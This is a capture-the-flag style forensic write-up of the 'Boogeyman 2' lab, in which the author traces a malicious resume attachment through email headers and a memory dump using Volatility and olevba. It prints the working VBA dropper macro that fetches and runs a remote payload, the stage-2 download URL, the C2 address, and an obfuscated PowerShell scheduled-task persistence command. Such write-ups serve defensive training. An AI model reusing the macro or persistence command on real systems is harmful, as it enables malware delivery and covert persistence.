# Boogeyman 2

## Task 1 - Introduction

Set up your virtual environment
To successfully complete this room, you'll need to set up your virtual environment. This involves starting the Lab Machine, ensuring you're equipped with the necessary tools and access to tackle the challenges ahead.
Lab machineMachine info
Status:Off
Start Lab Machine

After having a severe attack from the Boogeyman, Quick Logistics LLC improved its security defences. However, the Boogeyman returns with new and improved tactics, techniques and procedures. 

In this room, you will be tasked to analyse the new tactics, techniques, and procedures (TTPs) of the threat group named Boogeyman. 

### Prerequisites

This room may require the combined knowledge gained from the SOC L1 Path. We recommend going through the following rooms before attempting this challenge.

  *  Phishing Analysis Fundamentals
  *  Phishing Analysis Tools
  *  Boogeyman 1
  *  Volatility

### Investigation Platform

Before we proceed, deploy the attached machine by clicking the Start Lab Machine button in the upper-right-hand corner of the task. It may take up to 3-5 minutes to initialise the services.

The machine will start in a split-screen view. If the VM is not visible, use the blue Show Split View button at the top-right of the page.

### Artefacts

For the investigation, you will be provided with the following artefacts:

  *  Copy of the phishing email.
  *  Memory dump of the victim's workstation.

You may find these files in the /home/ubuntu/Desktop/Artefacts directory.

### Tools

The provided VM contains the following tools at your disposal:

  *  Volatility - an open-source framework for extracting digital artefacts from volatile memory (RAM) samples.
 
 ```   
    ubuntu@tryhackme:~
    
    ubuntu@tryhackme$ # Volatility usage:
    ubuntu@tryhackme$ vol -f memorydump.raw <plugin>
    
    # To list all available plugins
    ubuntu@tryhackme$ vol -f memorydump.raw -h
```
Note: Volatility may take a few minutes to parse the memory dump and run the plugin. For plugin reference, check the Volatility 3 documentation.

  * Olevba - a tool for analysing and extracting VBA macros from Microsoft Office documents. This tool is also a part of the Oletools suite.

```
    ubuntu@tryhackme:~
    ubuntu@tryhackme$ # Olevba usage:
    ubuntu@tryhackme$ olevba document.doc
```            

### Answer the questions below

I am now ready for round 2 with the Boogeyman!
```
Click Button
```

## Task 2

Spear Phishing Human Resources

### The Boogeyman is back!

Maxine, a Human Resource Specialist working for Quick Logistics LLC, received an application from one of the open positions in the company. Unbeknownst to her, the attached resume was malicious and compromised her workstation.


The security team was able to flag some suspicious commands executed on the workstation of Maxine, which prompted the investigation. Given this, you are tasked to analyse and assess the impact of the compromise.


### Answer the questions below

1. What email was used to send the phishing email?

I used grep to find `@` symbol in the `.eml` file ad this revealed the answers for the first 2 questions.

```
   griptape@thm:~/.../Artefacts$ grep "@" Resume\ -\ Application\ for\ Junior\ IT\ Analyst\ Role.eml 
   From: "westaylor23@outlook.com" <westaylor23@outlook.com>
   To: "maxine.beck@quicklogisticsorg.onmicrosoft.com"
     <maxine.beck@quicklogisticsorg.onmicrosoft.com>
    <JH0PR03MB78541136716E68374440129EA119A@JH0PR03MB7854.apcprd03.prod.outlook.com>
   Return-Path: westaylor23@outlook.com
```



2. What is the email of the victim employee?



3. What is the name of the attached malicious document?

I again used grep to find the name of the attachment.

  griptape@thm:~/.../Artefacts$ grep "attach" Resume\ -\ Application\ for\ Junior\ IT\ Analyst\ Role.eml 
  I have attached my resume to this email for your review.
  <div class=3D"ContentPasted0">I have attached my resume to this email for y=
  Content-Disposition: attachment; filename="Resume_WesleyTaylor.doc"; size=64000;



4. What is the MD5 hash of the malicious attachment?

To get the MD5 hash of the malicious, I had to extract it from the raw memory image using `volatility`.

```
  griptape@thm:~/.../Artefacts$ vol -f WKSTN-2961.raw filescan | grep -iE ".doc"
  0xe58f7e8ae830.0\Windows\System32\shdocvw.dll
  0xe58f86465740  \Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  0xe58f878c1420  \Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  0xe58f878d2250  \Users\maxine.beck\Documents
  0xe58f8820b110  \Users\maxine.beck\Documents\Outlook Files\Outlook.pst
  0xe58f8828a800  \Users\maxine.beck\Documents\Outlook Files\~Outlook.pst.tmp
  0xe58f8828c290  \Users\maxine.beck\Documents\Outlook Files\Outlook.pst
  0xe58f8928db00  \Users\maxine.beck\Documents
  griptape@thm:~/.../Artefacts$ vol -f WKSTN-2961.raw -o . windows.dumpfiles --physaddr 0x58f86465740
  Volatility 3 Framework 2.28.2
  Progress:  100.00   PDB scanning finished                        
  Cache FileObject  FileName  Result
      
  griptape@thm:~/.../Artefacts$ ls
  total 1024096
  drwxrwxr-x 2 griptape griptape       4096 Dec 22 12:31  .
  drwxrwxr-x 3 griptape griptape       4096 Dec 22 13:03  ..
  -rw-rw-r-- 1 griptape griptape        491 Dec 22 11:56  index.html
  -rw-rw-r-- 1 griptape griptape     104938 Aug 21  2023 'Resume - Application for Junior IT Analyst Role.eml'
  -rw-rw-r-- 1 griptape griptape      64000 Dec 22 12:04  Resume_WesleyTaylor.doc
  -rw-rw-r-- 1 griptape griptape 1048485888 Aug 21  2023  WKSTN-2961.raw
```

Now that I have dumpred the malicious file, I ran `md5sum` against the file.

  griptape@thm:~/.../Artefacts$ md5sum Resume_WesleyTaylor.doc 
  xxxxxxxxxxxxxxxb95804352ebec6c5b  Resume_WesleyTaylor.doc



5. What URL is used to download the stage 2 payload based on the document's macro?

Using the hint from above, I used `olvba` to get the URL for the payload.

```
  griptape@thm:~/.../Artefacts$ olevba Resume_WesleyTaylor.doc 
  XLMMacroDeobfuscator: pywin32 is not installed (only is required if you want to use MS Excel)
  olevba 0.60.2 on Python 3.12.3 - http://decalage.info/python/oletools
  ===============================================================================
  FILE: Resume_WesleyTaylor.doc
  Type: OLE
  -------------------------------------------------------------------------------
  VBA MACRO ThisDocument.cls 
  in file: Resume_WesleyTaylor.doc - OLE stream: 'Macros/VBA/ThisDocument'
  - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
  (empty macro)
  -------------------------------------------------------------------------------
  VBA MACRO NewMacros.bas 
  in file: Resume_WesleyTaylor.doc - OLE stream: 'Macros/VBA/NewMacros'
  - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
  Sub AutoOpen()
  
  spath = "C:\ProgramData\"
  Dim xHttp: Set xHttp = CreateObject("Microsoft.XMLHTTP")
  Dim bStrm: Set bStrm = CreateObject("Adodb.Stream")
  xHttp.Open "GET", "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png", False
  xHttp.Send
  With bStrm
      .Type = 1
      .Open
      .write xHttp.responseBody
      .savetofile spath & "\update.js", 2
  End With
  
  Set shell_object = CreateObject("WScript.Shell")
  shell_object.Exec ("wscript.exe C:\ProgramData\update.js")
  
  End Sub
  +----------+--------------------+---------------------------------------------+
  |Type      |Keyword             |Description                                  |
  +----------+--------------------+---------------------------------------------+
  |AutoExec  |AutoOpen            |Runs when the Word document is opened        |
  |Suspicious|Open                |May open a file                              |
  |Suspicious|write               |May write to a file (if combined with Open)  |
  |Suspicious|Adodb.Stream        |May create a text file                       |
  |Suspicious|savetofile          |May create a text file                       |
  |Suspicious|Shell               |May run an executable file or a system       |
  |          |                    |command                                      |
  |Suspicious|WScript.Shell       |May run an executable file or a system       |
  |          |                    |command                                      |
  |Suspicious|CreateObject        |May create an OLE object                     |
  |Suspicious|Microsoft.XMLHTTP   |May download files from the Internet         |
  |Suspicious|Exec                |May run an executable file or a system       |
  |          |                    |command using Excel 4 Macros (XLM/XLF)       |
  |Suspicious|Hex Strings         |Hex-encoded strings were detected, may be    |
  |          |                    |used to obfuscate strings (option --decode to|
  |          |                    |see all)                                     |
  |IOC       |https://files.boogey|URL                                          |
  |          |manisback.lol/aa2a9c|                                             |
  |          |53cbb80416d3b47d8553|                                             |
  |          |8d9971/update.png   |                                             |
  |IOC       |update.js           |Executable file name                         |
  |IOC       |wscript.exe         |Executable file name                         |
  +----------+--------------------+---------------------------------------------+
```



6. What is the name of the process that executed the newly downloaded stage 2 payload?

The name of the process and the file path of the payload is in the `olevba` output.

  shell_object.Exec ("wscript.exe C:\ProgramData\update.js")




7. What is the full file path of the malicious stage 2 payload?



8. What is the PID of the process that executed the stage 2 payload?

Using `volatility` with the `psscan` plugin, I could `grep` the output for `wcript.exe` and get the answers for the next 2 questions.

```
  griptape@thm:~/.../Artefacts$ vol -f WKSTN-2961.raw windows.psscan.PsScan | grep "wscript.exe"
  4260  1124  wscript.exe 0xe58f864ca0c0  6 - 3 False 2023-08-21 14:12:47.000000 UTC  N/A Disabled
```


9. What is the parent PID of the process that executed the stage 2 payload?



10. What URL is used to download the malicious binary executed by the stage 2 payload?

Knowing the URL from the `olevba` output, I ran `strings` against the memory dump and grepped for "https://files.boogeymanisback.lol"

```
  griptape@thm:~/.../Artefacts$ strings WKSTN-2961.raw | grep "https://files.boogeymanisback.lol"
  var url = "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe"
  https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png
  https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png
  var url = "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe"
  https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png
  var url = "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe"
  var url = "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe"
```


11. What is the PID of the malicious process used to establish the C2 connection?

I used the `PsTree` plugin  and grepped for the PID 4260, this gave me the answer to this and the next question.

```
  griptape@thm:~/.../Artefacts$ vol -f WKSTN-2961.raw windows.pstree | grep 4260
  ***** 4260  1124  wscript.exe 0xe58f864ca0c0  6 - 3 False 2023-08-21 14:12:47.000000 UTC  N/A \Device\HarddiskVolume2\Windows\System32\wscript.exe  wscript.exe C:\ProgramData\update.js  C:\Windows\SYSTEM32\wscript.exe
  ****** 6216 4260  updater.exe 0xe58f87ac0080  18  - 3 False 2023-08-21 14:12:48.000000 UTC  N/A \Device\HarddiskVolume2\Windows\Tasks\updater.exe "C:\Windows\Tasks\updater.exe"  C:\Windows\Tasks\updater.exe
```


12. What is the full file path of the malicious process used to establish the C2 connection?




13. What is the IP address and port of the C2 connection initiated by the malicious binary? (Format: IP address:port)

I had to use the `volatility` help for many of the questions and this one was no different. In the help, I found `windows.netscan.NetScan` plugin and thought that might help. Running that plugin and grepping for the PID recvealed the answer.

```
  griptape@thm:~/.../Artefacts$ vol -f WKSTN-2961.raw windows.netscan | grep 6216
  0xe58f812ab6b0.0UDPv4 0.0.0.0 0DB scan*ing fin0shed           6216  updater.exe 2023-08-21 14:12:48.000000 UTC
  0xe58f84d95010  TCPv4 10.10.49.181  63299 128.199.95.189  8080  CLOSED  6216  updater.exe 2023-08-21 14:14:26.000000 UTC
  0xe58f86455010  TCPv4 10.10.49.181  63350 128.199.95.189  8080  CLOSED  6216  updater.exe 2023-08-21 14:16:11.000000 UTC
  0xe58f86b1b770  TCPv4 10.10.49.181  63331 128.199.95.189  8080  CLOSED  6216  updater.exe 2023-08-21 14:15:17.000000 UTC
  0xe58f86b73010  TCPv4 10.10.49.181  63308 128.199.95.189  8080  CLOSED  6216  updater.exe 2023-08-21 14:14:39.000000 UTC
  0xe58f86b9ebf0  TCPv4 10.10.49.181  63291 128.199.95.189  8080  CLOSED  6216  updater.exe 2023-08-21 14:14:13.000000 UTC
  0xe58f8741ebf0  TCPv4 10.10.49.181  63348 128.199.95.189  8080  CLOSED  6216  updater.exe 2023-08-21 14:16:05.000000 UTC
  0xe58f8760dbf0  TCPv4 10.10.49.181  63298 128.199.95.189  8080  CLOSED  6216  updater.exe 2023-08-21 14:14:24.000000 UTC
  0xe58f8797fc40  UDPv4 0.0.0.0 0 * 0   6216  updater.exe 2023-08-21 14:12:48.000000 UTC
  0xe58f87980180  UDPv4 0.0.0.0 0 * 0   6216  updater.exe 2023-08-21 14:12:48.000000 UTC
  0xe58f87980180  UDPv6 ::  0 * 0   6216  updater.exe 2023-08-21 14:12:48.000000 UTC
  0xe58f87980570  UDPv4 0.0.0.0 0 * 0   6216  updater.exe 2023-08-21 14:12:48.000000 UTC
  0xe58f87980570  UDPv6 ::  0 * 0   6216  updater.exe 2023-08-21 14:12:48.000000 UTC
  0xe58f87e81bf0  TCPv4 10.10.49.181  63339 128.199.95.189  8080  CLOSED  6216  updater.exe 2023-08-21 14:15:40.000000 UTC
```



14. What is the full file path of the malicious email attachment based on the memory dump?

Strings and grep came in clutch again for the next 2 questions.

```
  griptape@thm:~/.../Artefacts$ strings WKSTN-2961.raw | grep "Resume_WesleyTaylor"
  Content-Type: application/msword; name="Resume_WesleyTaylor.doc"
  Content-Description: Resume_WesleyTaylor.doc
  Content-Disposition: attachment; filename="Resume_WesleyTaylor.doc"; size=64000;
  Resume_WesleyTaylor.LNK=0
  Resume_WesleyTaylor.LNK=0
  "C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc" /o ""
  k\WQHGZCFI\Resume_WesleyTaylor (G
  C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  CFI\Resume_WesleyTaylor (002).do
  "C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  "C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  "C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  QHGZCFI\Resume_WesleyTaylor (002"B0
  "C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  tCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
  Resume_WesleyTaylor (002)
  QHGZCFI\Resume_WesleyTaylor (002"B0
  Resume_WesleyTaylor (002)
```


15. The attacker implanted a scheduled task right after establishing the c2 callback. What is the full command used by the attacker to maintain persistent access?

```
  griptape@thm:~/.../Artefacts$ strings WKSTN-2961.raw | grep "schtasks /Create"
  BkAGUAcgBzAC4AQQBkAGQAKAAiAEMAbwBvAGsAaQBlACIALAAiAGgAbABGAEsAcwBBAE8AagA9AFkAYgBNAEwANwAxAGsAUgBtAEsAZQBBADUAMAAzAE0AOABWAGoAcwA4AFcAOABXADQAZgBZAD0AIgApADsAJABkAGEAdABhAD0AJAB3AGMALgBEAG8AdwBuAGwAbwBhAGQARABhAHQAYQAoACQAcwBlAHIAKwAkAHQAKQA7ACQAaQB2AD0AJABkAGEAdABhAFsAMAAuAC4AMwBdADsAJABkAGEAdABhAD0AJABkAGEAdABhAFsANAAuAC4AJABkAGEAdABhAC4AbABlAG4AZwB0AGgAXQA7AC0AagBvAGkAbgBbAEMAaABhAHIAWwBdAF0AKAAmACAAJABSACAAJABkAGEAdABhACAAKAAkAEkAVgArACQASwApACkAfABJAEUAWAA=;schtasks /Create /F /SC DAILY /ST 09:00 /TN Updater /TR 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c \"IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))\"';'Schtasks persistence established using listener http stored in HKCU:\Software\Microsoft\Windows\CurrentVersion\debug with Updater daily trigger at 09:00.'
```


